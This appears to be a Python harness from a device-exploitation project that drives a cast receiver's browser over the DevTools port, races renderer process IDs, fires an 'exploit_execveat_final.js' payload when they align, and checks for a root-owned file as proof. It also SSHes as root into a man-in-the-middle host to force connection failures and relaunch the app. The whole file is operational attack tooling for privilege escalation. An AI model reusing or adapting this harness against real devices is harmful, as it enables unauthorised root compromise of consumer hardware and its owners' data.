#!/usr/bin/env python3
"""Fast alignment loop using navigation-only cycles (dgap ~4-11, ~4s/cycle).
Fires exploit_execveat_final.js the instant gap==0."""
import subprocess, re, json, time, sys
IP='192.168.9.96'
H='/home/ubuntu/ws/HackoogleMini/work/wip-2026-12-21/'
FINAL='/tmp/exploit_execveat_final.js'
def run(cmd,t=40):
    try: return subprocess.run(cmd,shell=True,capture_output=True,text=True,timeout=t).stdout
    except subprocess.TimeoutExpired: return ''
def cdp_ok(): return run("curl -s -m 2 http://%s:9222/json"%IP,3).strip().startswith('[')
def procs(n=4):
    for _ in range(n):
        out=run("timeout 12 node /tmp/getprocessinfo.mjs",13)
        try:
            j=json.loads(out.strip().splitlines()[-1])
            if j: return j
        except Exception: pass
        time.sleep(0.25)
    return None
def innerP(n=12):
    for _ in range(n):
        out=run('timeout 12 node /tmp/cdp_eval.mjs "$(cat /tmp/exploit_pidtid.js)"',13)
        m=re.search(r'ret=(\d+)',out)
        if m: return int(m.group(1))>>16
        time.sleep(0.2)
    return None
def nav(url):
    return run("timeout 20 node /tmp/lstmp.mjs '%s' >/dev/null 2>&1"%url,21)
def recover():
    print('  [recover]',flush=True)
    run('ssh -o BatchMode=yes -o ConnectTimeout=8 root@192.168.9.72 \'L=/home/tkiethuynh/mitm/mitm.log; n0=$(grep -c FAIL_CONN $L); touch /home/tkiethuynh/mitm/fail_conn; for i in $(seq 1 20); do sleep 2; n=$(grep -c FAIL_CONN $L); [ $((n-n0)) -ge 4 ] && break; done; sleep 2; rm -f /home/tkiethuynh/mitm/fail_conn\' >/dev/null 2>&1',60)
    run('timeout 30 python3 /tmp/cast_relaunch.py >/dev/null 2>&1',32)
    for _ in range(20):
        time.sleep(0.6)
        if cdp_ok(): return True
    return False
def proof():
    out=run("timeout 18 node /tmp/list_dir2.mjs 'file:///data/' 1300 noback",19)
    try:
        d=json.loads(out.strip().splitlines()[-1]); return [n for n in d['names'] if n in ('root_id',)]
    except Exception: return None
def fire():
    return run('timeout 25 node /tmp/cdp_eval.mjs "$(cat %s)"'%FINAL,26).strip()[-200:]
if __name__=='__main__':
    budget=float(sys.argv[1]) if len(sys.argv)>1 else 1800
    end=time.time()+budget
    if not cdp_ok() and not recover(): print('no cdp'); sys.exit(1)
    nav('https://cast.001060.xyz/receiver.html')
    cyc=0; best=9999
    while time.time()<end:
        if not cdp_ok():
            if not recover(): print('lost'); sys.exit(1)
        b=procs(); ids={x['id'] for x in b if x['type']=='renderer'} if b else set()
        cyc+=1
        nav('file:///tmp/')
        P=innerP()
        s=procs()
        if not s or P is None:
            print('c%d measure fail P=%s'%(cyc,P),flush=True); nav('https://cast.001060.xyz/receiver.html'); continue
        new=[x['id'] for x in s if x['type']=='renderer' and x['id'] not in ids]
        G=max(new) if new else None
        if G is None:
            G=max(x['id'] for x in s if x['type']=='renderer') if s else None
            tag='fallback'
        else: tag=''
        if G is None:
            print('c%d no G'%cyc,flush=True); nav('https://cast.001060.xyz/receiver.html'); continue
        gap=(P-G)%4096
        if gap<best: best=gap
        print('c%d P=%d G=%d gap=%d best=%d %s'%(cyc,P,G,gap,best,tag),flush=True)
        if gap==0:
            print('*** FIRING ***',flush=True)
            r=fire(); print('fire:',r,flush=True)
            time.sleep(5)
            p=proof(); print('proof /data:',p,flush=True)
            json.dump({'P':P,'G':G,'r':r,'proof':p},open('/tmp/hit.json','w'))
            sys.exit(0)
        nav('https://cast.001060.xyz/receiver.html')
    print('done cycles',cyc,'best',best)
